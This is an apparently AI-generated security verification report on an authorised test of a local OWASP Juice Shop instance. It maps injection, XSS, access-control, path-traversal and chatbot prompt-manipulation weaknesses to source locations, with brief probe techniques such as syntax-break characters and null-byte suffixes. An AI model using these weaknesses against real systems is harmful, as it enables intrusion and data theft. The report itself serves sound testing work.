# Verification report

- **Target:** http://127.0.0.1:32768 (local) · build unknown
- **Assessment:** /home/runner/work/appsec-analyzer-test/appsec-analyzer-test/.work/runs/juice-shop/standard/20261227-211446/assessment/appsec-assessment-juice-shop-standard.yaml · [the Analyzer's report](../assessment/appsec-assessment-juice-shop-standard.html)
- **Run:** 2026-12-27 23:06 CET · AppSec Verifier 0.1.0a1 (445e7aa7, 2026-12-27) · model claude-sonnet-5 · effort low
- **Mode:** intrusive, writes allowed; what the test created stays on the target
- **Scope:** scope file of appsec-analyzer-test suite
- **Authorisation:** confirmed (ci-flag) at 2026-12-27 23:04 CET
- **Run plan:** made by the model before the first test, see [the plan](#run-plan)
- **Evidence:** the proofs of concept and screenshots may show target data; review before sharing.

## This run

- **Status** Partial · time limit reached
- **Coverage** 58/58 scheduled findings started (100%) · 64/66 runs including variants
- **Undecided** 1 other (by attempt)
- **Confirmed in code, no runtime result** 13 insufficient evidence · 13 other · 3 no progress · 1 limit reached (by attempt)
- **Weakness only in code, no runtime result** 6 other · 4 insufficient evidence · 2 no progress · 1 limit reached (by attempt)
- **Test agent** 494 model calls · 4540.37s · $7.8848 at API prices
- **Technical QA** 66 model calls · 847.93s · $2.8335 at API prices
- **Presentation** 57 model calls · 634.35s · $1.0621 at API prices
- **Evidence QA** 35 model calls · 296.94s · $1.1408 at API prices

## Summary

🟥 **17 verified** · 🟦 27 confirmed in code · ⚪ 12 weakness only · 🟨 1 undecided · ▫ 8 not tested · 60 unsupported or incomplete · 125 of 125 findings selected

**Confirmed by assessment severity** 4 critical · 11 high · 2 medium

**Findings requiring review (18)**

- [T-079](#t-079) · Technical QA needs attention
- [T-071](#t-071) · Technical QA needs attention
- [T-068](#t-068) · Technical QA needs attention
- [T-069](#t-069) · Technical QA needs attention
- [T-070](#t-070) · Technical QA needs attention
- [T-074](#t-074) · Technical QA needs attention
- [T-082](#t-082) · Technical QA needs attention
- [T-133](#t-133) · Technical QA needs attention
- [T-119](#t-119) · Technical QA needs attention
- [T-116](#t-116) · Technical QA needs attention
- [T-123](#t-123) · Technical QA needs attention
- [T-137](#t-137) · Technical QA needs attention
- [T-045](#t-045) · 4 open evidence issues
- [T-095](#t-095) · Technical QA needs attention
- [T-109](#t-109) · Technical QA needs attention
- [T-001](#t-001) · Technical QA needs attention
- [T-099](#t-099) · Technical QA needs attention
- [T-046](#t-046) · Technical QA needs attention

**Coverage gaps** 60 unsupported or incomplete · 4 contradicted in code · 3 missing prerequisites · 1 other or unknown

**Coverage by category**

| Category | Selected | Tested | Verified | Confirmed in code | Weakness only | Negative | Undecided | Blocked | Other untested |
| --- | --- | --- | --- | --- | --- | --- | --- | --- | --- |
| SQL injection | 3 | 3 | 3 | 0 | 0 | 0 | 0 | 0 | 0 |
| Code injection | 3 | 3 | 1 | 1 | 1 | 0 | 0 | 0 | 0 |
| Template injection | 2 | 2 | 0 | 2 | 0 | 0 | 0 | 0 | 0 |
| Access control | 37 | 32 | 7 | 18 | 6 | 0 | 1 | 1 | 4 |
| Path traversal | 6 | 5 | 1 | 3 | 1 | 0 | 0 | 0 | 1 |
| Server-Side Request Forgery (SSRF) | 1 | 1 | 0 | 1 | 0 | 0 | 0 | 0 | 0 |
| NoSQL injection | 4 | 4 | 3 | 1 | 0 | 0 | 0 | 0 | 0 |
| Cross-Site Scripting (XSS) | 6 | 6 | 2 | 1 | 3 | 0 | 0 | 0 | 0 |
| Open redirect | 1 | 1 | 0 | 0 | 1 | 0 | 0 | 0 | 0 |
| Other | 60 | 0 | 0 | 0 | 0 | 0 | 0 | 0 | 60 |
| Session cookies | 2 | 0 | 0 | 0 | 0 | 0 | 0 | 2 | 0 |

Negative covers tests that did not reproduce the weakness or were blocked by a control. Blocked findings lacked prerequisites or write permission. Verified includes findings shown without exploit. Confirmed in code covers findings the static analysis confirmed and the runtime test gave no result for. Weakness only covers findings the static analysis showed as a weakness without a self-standing exploit, where the runtime test gave no result.

### SQL injection · 3 of 3 verified

| Result | Finding | Severity | What the test showed |
| --- | --- | --- | --- |
| 🟥 **Verified** | [T-011](#t-011) · SQL injection in login credential query — routes/login.ts:34 | 🔴 Critical | A syntax break in the declared input raised a backend engine error that its balanced counterpart did not. |
| 🟥 **Verified** | [T-002](#t-002) · SQL injection in product search query — routes/search.ts:23 | 🔴 Critical | A syntax break in the declared input raised a backend engine error that its balanced counterpart did not. |
| 🟥 **Verified** | [T-034](#t-034) · SQL injection in product search query — routes/search.ts:23 | 🔴 Critical | A syntax break in the declared input raised a backend engine error that its balanced counterpart did not. |

### Code injection · 1 of 3 verified

| Result | Finding | Severity | What the test showed |
| --- | --- | --- | --- |
| 🟥 **Verified** | [T-012](#t-012) · Code execution — routes/userProfile.ts:65 | **🔴 Critical → 🔴 Critical** | Each control's freshly computed result appeared in its own answer. |
| 🟦 Confirmed in code | [T-059](#t-059) · Server-side eval of stored username — routes/userProfile.ts:65 | 🔴 Critical | Runtime test: no result. No proof: the test ran, but fresh arithmetic results were not returned in the controls' answers. |
| ⚪ Weakness only | [T-035](#t-035) · Attacker-controlled order lines evaluated in notevil — routes/b2bOrder.ts:23 | 🟠 High | Runtime test: no result. Agent stuck: it used the finding's three test plans without a proof. A new run may get further. |

### Template injection · 0 of 2 verified

| Result | Finding | Severity | What the test showed |
| --- | --- | --- | --- |
| 🟦 Confirmed in code · Technical QA needs attention | [T-079](#t-079) · Template injection — routes/userProfile.ts:90 | 🟠 High | Runtime test: no result. No proof: the test ran, but fresh arithmetic results were not returned in the controls' answers. |
| 🟦 Confirmed in code | [T-042](#t-042) · Input compiled as template source — routes/userProfile.ts:90 | 🟠 High | Runtime test: no result. No proof: the test ran, but no syntax break raised a database error. |

### Access control · 7 of 32 verified

| Result | Finding | Severity | What the test showed |
| --- | --- | --- | --- |
| 🟥 **Verified** | [T-048](#t-048) · Unauthenticated directory listing of keys and access logs — server.ts:300 | 🟠 High | Without a login the same answer as account-1, compared in code; a random path next to it: 200. |
| 🟥 **Verified** | [T-072](#t-072) · Server log files are served without authentication or role check — server.ts:306 | 🟠 High | Without a login the same answer as admin-1, compared in code; a random path next to it: 404. |
| 🟥 **Verified** | [T-062](#t-062) · Any authenticated user can read any user record by ID — server.ts:395 | 🟠 High | Another account got the owner's identical answer for a record that names the owner's user name. |
| 🟥 **Verified** | [T-081](#t-081) · Authentication details exposed to any — routes/authenticatedUsers.ts:12 | 🟠 High | A normal account got the same answer as the privileged account. |
| 🟥 **Verified** | [T-076](#t-076) · Any authenticated user can list all complaints — server.ts:411 | 🟠 High | account-2 read the record that account-1 created, with its marker; without a login the marker did not show. |
| 🟥 **Verified (1 of 2 locations)** | [T-075](#t-075) · Missing authorization on product update and basket item routes | 🟠 High | A request without a login changed a record that account-1 created; account-1's next read showed its marker. |
| 🟥 **Verified** | [T-077](#t-077) · Product update route lacks authentication and role check — server.ts:538 | 🟠 High | A request without a login changed a record that account-1 created; account-1's next read showed its marker. |
| 🟦 Confirmed in code · Technical QA needs attention | [T-071](#t-071) · Encryption key files are served without authentication or role — server.ts:301 | 🟠 High | Runtime test: no result. Needs a rule: access was observed, but no rule says it should be refused; access_rules or access_policies in the scope declare it. |
| 🟦 Confirmed in code | [T-061](#t-061) · Review update lacks ownership check — routes/updateProductReviews.ts:18 | 🟠 High | Runtime test: no result. Agent's assessment: Source confirms the vulnerable route PATCH /rest/products/reviews (routes/updateProductReviews.ts:18) takes body _id/message and updates via db.reviewsCollection.update with m |
| 🟦 Confirmed in code | [T-050](#t-050) · Basket read, checkout and coupon not bound to caller — routes/basket.ts:19 | 🟠 High | Runtime test: no result. No proof: the agent's confirmation failed the proof check: cite account-1's answered read of its own record, one whose complete answer names its user name and no other account's, or one whose ide |
| 🟦 Confirmed in code · Technical QA needs attention | [T-068](#t-068) · IDOR / broken object-level authorization — server.ts:640 | 🟠 High | Runtime test: no result. No proof: the agent's confirmation failed the proof check: cite account-1's answered read of its own record, one whose complete answer names its user name and no other account's, or one whose ide |
| 🟦 Confirmed in code (2 locations) · Technical QA needs attention | [T-069](#t-069) · Basket checkout lacks owner check | 🟠 High | Runtime test: no result. Agent's assessment: The accepted access-control plan requires a write that creates an owner's test basket record carrying the finding's marker, then a cross-account checkout of that marker-bearin |
| 🟦 Confirmed in code (2 locations) · Technical QA needs attention | [T-070](#t-070) · Basket coupon update lacks ownership check on basket id | 🟠 High | Runtime test: no result. No proof: only account-1 sent requests; the comparison with another account is missing. |
| 🟦 Confirmed in code | [T-063](#t-063) · IDOR / broken object-level authorization — server.ts:456 | 🟠 High | Runtime test: no result. No proof: only account-1 sent requests; the comparison with another account is missing. |
| 🟦 Confirmed in code | [T-060](#t-060) · Basket ownership check bypass — routes/basketItems.ts:37 | 🟠 High | Runtime test: no result. Agent stuck: the Verifier refused its steps repeatedly, the last a request this finding may not send. A new run may get further. |
| 🟦 Confirmed in code | [T-018](#t-018) · Passkey registration overwrites another user's — routes/passkey.ts:142 | 🟠 High | Runtime test: no result. Agent's assessment: The finding requires POSTing a crafted WebAuthn attestation to /rest/passkey/register-verify with a chosen credentialID matching a victim's existing passkey, so that the cerem |
| 🟦 Confirmed in code · Technical QA needs attention | [T-074](#t-074) · Any authenticated user can list all user accounts — server.ts:393 | 🟠 High | Runtime test: no result. Needs a rule: access was observed, but no rule says it should be refused; access_rules or access_policies in the scope declare it. |
| 🟦 Confirmed in code · Technical QA needs attention | [T-082](#t-082) · User list exposed to any authenticated caller — server.ts:638 | 🟠 High | Runtime test: no result. Needs a rule: access was observed, but no rule says it should be refused; access_rules or access_policies in the scope declare it. |
| 🟦 Confirmed in code | [T-080](#t-080) · Address update route lacks ownership check — server.ts:480 | 🟠 High | Runtime test: no result. Agent stuck: it kept repeating a step it had already taken. A new run may get further. |
| 🟦 Confirmed in code · Technical QA needs attention | [T-133](#t-133) · Basket ownership check and save use different — routes/basketItems.ts:42 | 🟡 Medium | Runtime test: no result. Agent's assessment: The finding requires sending a raw JSON body with duplicate 'BasketId' keys so the ownership check (reading the first value) and the save (reading the last value) diverge. |
| 🟦 Confirmed in code | [T-131](#t-131) · Product creation lacks an administrative role check — server.ts:399 | 🟡 Medium | Runtime test: no result. No proof: the agent's confirmation failed the proof check: declare an access-control plan using an operator-supplied test resource. |
| 🟦 Confirmed in code · Technical QA needs attention | [T-119](#t-119) · Order data matched by lossy masked email — routes/dataExport.ts:33 | 🟡 Medium | Runtime test: no result. Not possible: the input is the Authorization header, and the Verifier sends no custom headers. |
| 🟦 Confirmed in code | [T-135](#t-135) · Order tracking returns any order by id — routes/trackOrder.ts:18 | 🟡 Medium | Runtime test: no result. Agent's assessment: Both account-1 and account-2 currently have zero orders (order-history empty for both), so no order id belonging to either account exists to test the cross-identity-contrast p |
| 🟦 Confirmed in code | [T-136](#t-136) · Recycle records are readable by id without an owner check — server.ts:418 | 🟡 Medium | Runtime test: no result. No proof: the agent's confirmation failed the proof check: cite the owner's answered write that carries the marker. |
| 🟦 Confirmed in code | [T-138](#t-138) · Metrics endpoint exposed without authentication — server.ts:769 | 🟡 Medium | Runtime test: no result. No proof: the agent's confirmation failed the proof check: no indirect proof exists for this class; only code evaluation has one, the name test (VER-066). |
| ⚪ Weakness only | [T-047](#t-047) · Unauthenticated log and encryption key file serving — routes/logfileServer.ts:14 | 🟠 High | Runtime test: no result. No proof: the test ran, but the request as account-1 was not answered with content. |
| ⚪ Weakness only | [T-037](#t-037) · Basket item update not bound to the owning basket — routes/basketItems.ts:68 | 🟠 High | Runtime test: no result. No proof: only account-1 sent requests; the comparison with another account is missing. |
| ⚪ Weakness only · Technical QA needs attention | [T-116](#t-116) · Unauthenticated memories listing includes user records — routes/memory.ts:24 | 🟡 Medium | Runtime test: no result. Needs a rule: access was observed, but no rule says it should be refused; access_rules or access_policies in the scope declare it. |
| ⚪ Weakness only | [T-115](#t-115) · Whoami endpoint returns arbitrary user fields — routes/currentUser.ts:58 | 🟡 Medium | Runtime test: no result. No proof: the test ran, but the request without credentials did not receive the identical answer account-1 received; an answer that changes between requests or names the signed-in user is never i |
| ⚪ Weakness only · Technical QA needs attention | [T-123](#t-123) · Full user record embedded in JWT payload — routes/login.ts:24 | 🟡 Medium | Runtime test: no result. Agent's assessment: The finding claims the login JWT payload embeds the full user row including password hash. |
| ⚪ Weakness only · Technical QA needs attention | [T-137](#t-137) · Application configuration exposed without authentication — server.ts:644 | 🟡 Medium | Runtime test: no result. Needs a rule: access was observed, but no rule says it should be refused; access_rules or access_policies in the scope declare it. |
| 🟨 Undecided | [T-134](#t-134) · Order history keyed by vowel-masked email — routes/orderHistory.ts:17 | 🟡 Medium | No proof: only account-2 sent requests; the comparison with another account is missing. |

### Path traversal · 1 of 5 verified

| Result | Finding | Severity | What the test showed |
| --- | --- | --- | --- |
| 🟥 **Verified (2 of 2 locations)** · 4 open evidence issues | [T-045](#t-045) · Request-controlled layout and path enable local file read | **🟠 High → 🔴 Critical** | The response contained the content of the marker file. |
| 🟦 Confirmed in code | [T-033](#t-033) · Zip upload extraction allows path traversal file write — routes/fileUpload.ts:34 | 🟠 High | Runtime test: no result. Agent's assessment: The finding requires POSTing a multipart/form-data file upload containing a real ZIP archive with a traversal entry path (e.g. |
| 🟦 Confirmed in code | [T-032](#t-032) · Zip entry path traversal on complaint upload — routes/fileUpload.ts:34 | 🟠 High | Runtime test: no result. Agent's assessment: The finding requires uploading a multipart/form-data file (a zip with crafted entry paths) to POST /file-upload so the server's multer middleware populates req.file, which the |
| 🟦 Confirmed in code | [T-113](#t-113) · FTP allow-list bypass — routes/fileServer.ts:32 | 🟡 Medium | Runtime test: no result. Agent's assessment: The finding requires sending a null-byte suffix (%00.md) to bypass the extension allow-list. |
| ⚪ Weakness only | [T-112](#t-112) · Layout file read guarded only by a blocklist — routes/dataErasure.ts:104 | 🟡 Medium | Runtime test: no result. Agent's assessment: The sink at routes/dataErasure.ts:104 is reached via POST /dataerasure (router.post('/') mounted at /dataerasure in server.ts:694), confirmed only by source reading. |

### Server-Side Request Forgery (SSRF) · 0 of 1 verified

| Result | Finding | Severity | What the test showed |
| --- | --- | --- | --- |
| 🟦 Confirmed in code | [T-053](#t-053) · Server-side request forgery — routes/profileImageUrlUpload.ts:24 | 🟠 High | Runtime test: no result. Agent stuck: it kept repeating a step it had already taken. A new run may get further. |

### NoSQL injection · 3 of 4 verified

| Result | Finding | Severity | What the test showed |
| --- | --- | --- | --- |
| 🟥 **Verified** | [T-040](#t-040) · NoSQL JavaScript predicate injection — routes/showProductReviews.ts:36 | **🟠 High → 🔴 Critical** | The response followed the Verifier's fresh control values for the declared input. |
| 🟥 **Verified (2 of 2 locations)** | [T-041](#t-041) · NoSQL JavaScript injection in $where predicates | 🟠 High | The response followed the Verifier's fresh control values for the declared input. |
| 🟥 **Verified** | [T-096](#t-096) · NoSQL operator injection in review update — routes/updateProductReviews.ts:18 | **🟡 Medium → 🟠 High** | A syntax break in the declared input raised a backend engine error that its balanced counterpart did not. |
| 🟦 Confirmed in code · Technical QA needs attention | [T-095](#t-095) · NoSQL operator injection in review like — routes/likeProductReviews.ts:25 | 🟡 Medium | Runtime test: no result. No proof: the test ran, but the controls stopped at step 19, where control 'true #1' was refused (HTTP 403). |

### Cross-Site Scripting (XSS) · 2 of 6 verified

| Result | Finding | Severity | What the test showed |
| --- | --- | --- | --- |
| 🟥 **Verified** | [T-043](#t-043) · DOM XSS from search query parameter — search-result.component.ts:146 | 🟠 High | The injected script ran in the browser. |
| 🟥 **Verified** | [T-107](#t-107) · Stored XSS — administration.component.ts:74 | **🟡 Medium → 🟠 High** | The injected script ran in the browser. |
| 🟦 Confirmed in code · Technical QA needs attention | [T-109](#t-109) · Reflected XSS — track-result.component.ts:49 | 🟡 Medium | Runtime test: no result. No proof: the agent's confirmation failed the proof check: no indirect proof exists for this class; only code evaluation has one, the name test (VER-066). |
| ⚪ Weakness only (4 locations) · Technical QA needs attention | [T-001](#t-001) · Stored XSS from content marked trusted and rendered as HTML | 🟡 Medium | Runtime test: no result. The locations gave different results. Agent's assessment: The sink (last-login-ip.component.ts:40) renders lastLoginIp via innerHTML with bypassSecurityTrustHtml. |
| ⚪ Weakness only | [T-108](#t-108) · DOM XSS — data-export.component.ts:72 | 🟡 Medium | Runtime test: no result. Agent's assessment: The finding only declares POST /rest/user/data-export as its route. |
| ⚪ Weakness only · Technical QA needs attention | [T-099](#t-099) · Unsanitized login IP stored from header — routes/saveLoginIp.ts:32 | 🟡 Medium | Runtime test: no result. Not possible: the input is the true-client-ip header, and the Verifier sends no custom headers. |

### Open redirect · 0 of 1 verified

| Result | Finding | Severity | What the test showed |
| --- | --- | --- | --- |
| ⚪ Weakness only | [T-088](#t-088) · Redirect allowlist matched by substring — lib/insecurity.ts:136 | 🟡 Medium | Runtime test: no result. Agent stuck: it kept repeating a step it had already taken. A new run may get further. |

🟦 confirmed in code by the static analysis of AppSec Analyzer, without a result of the runtime test · ⚪ weakness only in the static analysis of AppSec Analyzer, without a result of the runtime test; its exploitability stays open · 🟥 verified, also without exploit · 🟧 undecided with supporting evidence · 🟨 undecided · ⬜ not verified: the tested requests did not show the weakness, which does not mean it is absent · ▫ not tested. Severity as in the assessment: 🔴 Critical, 🟠 High, 🟡 Medium, 🟢 Low.

Ratings changed after verification: [T-012](#t-012) confirmed with a checked proof: likelihood Medium → High; [T-045](#t-045) confirmed with a checked proof: likelihood Medium → High, severity High → Critical; [T-040](#t-040) confirmed with a checked proof: likelihood Medium → High, severity High → Critical; [T-096](#t-096) confirmed with a checked proof: likelihood Medium → High, severity Medium → High; [T-107](#t-107) confirmed with a checked proof: likelihood Medium → High, severity Medium → High.

### Not tested

| Finding | Severity | Why not tested |
| --- | --- | --- |
| <a id="t-008"></a>T-008 · Broken authorization — routes/order.ts:148 | 🔴 Critical | the Analyzer's code review contradicts this finding: server.ts line 386 mounts isAuthorized and appendUserId on /rest/basket before the checkout route, so appendUserId overwrites req.body.UserId with the token's user ID. |
| <a id="t-009"></a>T-009 · Broken authorization — routes/order.ts:150 | 🔴 Critical | the Analyzer's code review contradicts this finding: The router-level appendUserId on /rest/basket (server.ts 386) replaces req.body.UserId with the session user's ID before placeOrder runs. |
| <a id="t-010"></a>T-010 · Broken authorization — routes/order.ts:157 | 🔴 Critical | the Analyzer's code review contradicts this finding: The router-level appendUserId on /rest/basket (server.ts 386) overwrites req.body.UserId from the token, so the wallet increment uses the caller's own ID. |
| <a id="t-013"></a>T-013 · Registration accepts a privileged role from the request body — server.ts:452 | 🔴 Critical | no test method for CWE-915 |
| <a id="t-016"></a>T-016 · Passkey login issues session without verified signature — routes/passkey.ts:222 | 🟠 High | no test method for CWE-347 |
| <a id="t-017"></a>T-017 · Password change does not require current password — routes/changePassword.ts:39 | 🟠 High | no test method for CWE-620 |
| <a id="t-019"></a>T-019 · Non-cryptographic RNG for a secret/token — lib/insecurity.ts:53 | 🟠 High | no test method for CWE-330 |
| <a id="t-022"></a>T-022 · JWT verification does not pin the algorithm | 🟠 High | no test method for CWE-347 |
| <a id="t-023"></a>T-023 · Password reset accepts a security-question answer | 🟠 High | no test method for CWE-640 |
| <a id="t-024"></a>T-024 · Password reset relies on security answer — routes/resetPassword.ts:41 | 🟠 High | no test method for CWE-640 |
| <a id="t-025"></a>T-025 · OAuth login uses implicit flow without state, nonce — login.component.ts:173 | 🟠 High | no test method for CWE-352 |
| <a id="t-026"></a>T-026 · Password reset accepts a security-question answer | 🟠 High | no test method for CWE-640 |
| <a id="t-027"></a>T-027 · Password reset accepts a security-question — forgot-password.component.ts:96 | 🟠 High | no test method for CWE-640 |
| <a id="t-030"></a>T-030 · Predictable OAuth account password derived from email — oauth.component.ts:31 | 🟠 High | no test method for CWE-1391 |
| <a id="t-031"></a>T-031 · Unvalidated wallet balance credit without payment — routes/wallet.ts:27 | 🟠 High | no test method for CWE-20 |
| <a id="t-036"></a>T-036 · XML parser with external entities enabled — lib/xml.ts:35 | 🟠 High | no test method for CWE-611 |
| <a id="t-044"></a>T-044 · Passwords stored as unsalted MD5 in user model setter — models/user.ts:73 | 🟠 High | no test method for CWE-916 |
| <a id="t-046"></a>T-046 · Key, log and quarantine directories served without file — routes/keyServer.ts:14 | 🟠 High | no answered target request supports the proposed verdict |
| <a id="t-049"></a>T-049 · XML parser resolves external entities in uploads — lib/xml.ts:38 | 🟠 High | no test method for CWE-611 |
| <a id="t-052"></a>T-052 · Hardcoded TLS private key in Terraform | 🟠 High | no test method for CWE-798 |
| <a id="t-054"></a>T-054 · Passwords hashed with unsalted MD5 — lib/insecurity.ts:41 | 🟠 High | no test method for CWE-328 |
| <a id="t-055"></a>T-055 · Session token cookie set without HttpOnly, Secure — lib/insecurity.ts:192 | 🟠 High | needs the session cookie to check: session_checks in a scope file |
| <a id="t-056"></a>T-056 · Session JWT stored in localStorage and script-set cookie | 🟠 High | no test method for CWE-922 |
| <a id="t-057"></a>T-057 · Event loop blocked by busy-wait sleep — routes/showProductReviews.ts:23 | 🟠 High | no test method for CWE-400 |
| <a id="t-058"></a>T-058 · Deluxe upgrade without payment for unrecognised payment — routes/deluxe.ts:43 | 🟠 High | no test method for CWE-20 |
| <a id="t-078"></a>T-078 · Sensitive REST route registered without authentication — server.ts:679 | 🟠 High | the Analyzer's code review contradicts this finding: routes/checkKeys.ts only compares the submitted value to a fixed wallet key, flags a challenge solved and returns a message; it reads and changes no protected user dat |
| <a id="t-104"></a>T-104 · Third-party GitHub actions referenced by mutable tags or branch | 🟠 High | no test method for CWE-829 |
| <a id="t-144"></a>T-144 · Dependencies with known vulnerabilities | 🟠 High | no test method for CWE-1395 |
| <a id="t-083"></a>T-083 · Review author taken from request body — routes/createProductReviews.ts:26 | 🟡 Medium | no test method for CWE-290 |
| <a id="t-084"></a>T-084 · Chat trusts JWT payload decoded without signature — routes/chat.ts:45 | 🟡 Medium | no test method for CWE-347 |
| <a id="t-085"></a>T-085 · Password change enforces no strength policy — routes/changePassword.ts:19 | 🟡 Medium | no test method for CWE-521 |
| <a id="t-086"></a>T-086 · Hardcoded cookie signing secret — server.ts:319 | 🟡 Medium | no test method for CWE-798 |
| <a id="t-087"></a>T-087 · Login endpoint has no attempt limiting — server.ts:633 | 🟡 Medium | no test method for CWE-307 |
| <a id="t-089"></a>T-089 · Token verification ignores expiry, issuer and audience — lib/insecurity.ts:55 | 🟡 Medium | no test method for CWE-613 |
| <a id="t-090"></a>T-090 · Cookie-authenticated data erasure lacks CSRF — routes/dataErasure.ts:74 | 🟡 Medium | no test method for CWE-352 |
| <a id="t-091"></a>T-091 · Profile update accepts cross-site requests — routes/updateUserProfile.ts:17 | 🟡 Medium | no test method for CWE-352 |
| <a id="t-092"></a>T-092 · Cookie-authenticated profile update lacks — routes/updateUserProfile.ts:38 | 🟡 Medium | no test method for CWE-352 |
| <a id="t-093"></a>T-093 · Basket item update accepts client-supplied BasketId — routes/basketItems.ts:70 | 🟡 Medium | no test method for CWE-915 |
| <a id="t-094"></a>T-094 · Security answer creation accepts caller-chosen UserId — server.ts:538 | 🟡 Medium | no test method for CWE-915 |
| <a id="t-097"></a>T-097 · User-controlled text enters system prompt and tool results — routes/chat.ts:83 | 🟡 Medium | no test method for CWE-1427 |
| <a id="t-098"></a>T-098 · Client-controlled chat messages reach the model — routes/chat.ts:207 | 🟡 Medium | no test method for CWE-1427 |
| <a id="t-100"></a>T-100 · Missing Container Image Signing — ci.yml:1 | 🟡 Medium | no test method for CWE-347 |
| <a id="t-101"></a>T-101 · Remote install script piped to shell in deploy job — ci.yml:352 | 🟡 Medium | no test method for CWE-494 |
| <a id="t-102"></a>T-102 · Untrusted npm Install/Postinstall Scripts Enabled | 🟡 Medium | no test method for CWE-506 |
| <a id="t-103"></a>T-103 · Unpinned package installed in job — frontend-bundle-analysis.yml:42 | 🟡 Medium | no test method for CWE-829 |
| <a id="t-105"></a>T-105 · Unpinned global tool installs in release packaging — release.yml:58 | 🟡 Medium | no test method for CWE-829 |
| <a id="t-106"></a>T-106 · Container base images not pinned by digest | 🟡 Medium | no test method for CWE-1104 |
| <a id="t-110"></a>T-110 · Payment card numbers stored in plaintext — models/card.ts:38 | 🟡 Medium | no test method for CWE-312 |
| <a id="t-111"></a>T-111 · Hardcoded HMAC key protects security answers | 🟡 Medium | no test method for CWE-798 |
| <a id="t-114"></a>T-114 · Poison null byte bypasses ftp file extension — routes/fileServer.ts:27 | 🟡 Medium | no test method for CWE-158 |
| <a id="t-117"></a>T-117 · Security question endpoint reveals — routes/securityQuestion.ts:24 | 🟡 Medium | no test method for CWE-204 |
| <a id="t-118"></a>T-118 · Load balancer HTTP listener forwards without HTTPS redirect | 🟡 Medium | no test method for CWE-319 |
| <a id="t-120"></a>T-120 · Compute Resource With a Public IP Address — main.tf:109 | 🟡 Medium | no test method for CWE-668 |
| <a id="t-121"></a>T-121 · Compute Resource With a Public IP Address — terraform/main.tf:109 | 🟡 Medium | no test method for CWE-668 |
| <a id="t-122"></a>T-122 · Session token cookie set without HttpOnly — routes/updateUserProfile.ts:42 | 🟡 Medium | needs the session cookie to check: session_checks in a scope file |
| <a id="t-124"></a>T-124 · Passwords sent in GET query string on change — user.service.ts:54 | 🟡 Medium | no test method for CWE-598 |
| <a id="t-125"></a>T-125 · OAuth access token placed in URL query string and fragment — user.service.ts:68 | 🟡 Medium | no test method for CWE-598 |
| <a id="t-126"></a>T-126 · Hard-coded wallet mnemonic in source — routes/checkKeys.ts:10 | 🟡 Medium | no test method for CWE-798 |
| <a id="t-127"></a>T-127 · Unbounded chat requests enable resource and cost exhaustion — routes/chat.ts:210 | 🟡 Medium | no test method for CWE-770 |
| <a id="t-128"></a>T-128 · Password-reset rate limiter keyed on spoofable header — server.ts:376 | 🟡 Medium | no test method for CWE-799 |
| <a id="t-129"></a>T-129 · Unbounded wallet address set growth from unvalidated — routes/web3Wallet.ts:16 | 🟡 Medium | no test method for CWE-770 |
| <a id="t-130"></a>T-130 · Coupon discount limit enforced only in system prompt — routes/chat.ts:185 | 🟡 Medium | no test method for CWE-20 |
| <a id="t-132"></a>T-132 · Any logged-in user can delete any feedback — server.ts:538 | 🟡 Medium | every request the finding names is a DELETE, which the Verifier never sends |
| <a id="t-139"></a>T-139 · Review author taken from request body — routes/createProductReviews.ts:26 | 🟡 Medium | no test method for CWE-915 |
| <a id="t-140"></a>T-140 · Chatbot coupon cap enforced only in prompt — routes/chat.ts:185 | 🟡 Medium | no test method for CWE-1427 |
| <a id="t-141"></a>T-141 · Final Container Stage Lacks a Known Non-Root User — Dockerfile:1 | 🟡 Medium | no test method for CWE-250 |
| <a id="t-142"></a>T-142 · Missing Workflow Permissions Block | 🟡 Medium | no test method for CWE-732 |
| <a id="t-143"></a>T-143 · Deployment lacks browser or transport protections | 🟡 Medium | no test method for CWE-693 |

## Tested findings

### SQL injection

<a id="t-011"></a>
#### 🟥 T-011 · SQL injection in login credential query — routes/login.ts:34

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟥 **Verified**, medium confidence | 🔴 Critical, unchanged | CWE-89 · injection | not-reviewed | 2026-12-27 23:07 CET | [F-011](../assessment/appsec-assessment-juice-shop-standard.html#t-011) |

**What the test showed:** SQL injection through email, because only a syntax break in email makes the backend fail with an engine error.

- ✓ **Why this proves it:** Only the syntax break raised a backend engine error, its balanced counterpart did not, so the backend parses the input as code.
- ✓ **All steps:** balanced "'", steps 4, 10: no engine error; balanced '"', steps 6, 12: no engine error; balanced '`', steps 8, 14: no engine error; syntax break "'", steps 3, 9: engine error; syntax break '"', steps 5, 11: no engine error; syntax break '`', steps 7, 13: no engine error.

The Verifier checked this in code against the recorded steps; a model's verdict alone never confirms.

- **Limits:** Only the cited requests are covered. Further effects such as a login bypass require separate proof.
- **Application screenshot:** none, no application page showing the confirmed effect was captured.

**Requests** (bold: the steps the proof rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| **3** | `POST /rest/user/login` | anonymous | 500, 1449 bytes |
| **4** | `POST /rest/user/login` | anonymous | 401, 26 bytes |
| **5** | `POST /rest/user/login` | anonymous | 401, 26 bytes |
| **6** | `POST /rest/user/login` | anonymous | 401, 26 bytes |
| **7** | `POST /rest/user/login` | anonymous | 401, 26 bytes |
| **8** | `POST /rest/user/login` | anonymous | 401, 26 bytes |
| **9** | `POST /rest/user/login` | anonymous | 500, 1449 bytes |
| **10** | `POST /rest/user/login` | anonymous | 401, 26 bytes |
| **11** | `POST /rest/user/login` | anonymous | 401, 26 bytes |
| **12** | `POST /rest/user/login` | anonymous | 401, 26 bytes |
| **13** | `POST /rest/user/login` | anonymous | 401, 26 bytes |
| **14** | `POST /rest/user/login` | anonymous | 401, 26 bytes |

##### Evidence images

![Evidence image evidence/T-011-6bb3a8d3f14a6266-sql-injection-in-login-credential-query-http-1.png](evidence/T-011-6bb3a8d3f14a6266-sql-injection-in-login-credential-query-http-1.png)

![Evidence image evidence/T-011-6bb3a8d3f14a6266-sql-injection-in-login-credential-query-http-3.png](evidence/T-011-6bb3a8d3f14a6266-sql-injection-in-login-credential-query-http-3.png)

![Evidence image evidence/T-011-6bb3a8d3f14a6266-sql-injection-in-login-credential-query-explanation-1.png](evidence/T-011-6bb3a8d3f14a6266-sql-injection-in-login-credential-query-explanation-1.png)


##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-011-6bb3a8d3f14a6266-poc.har`.

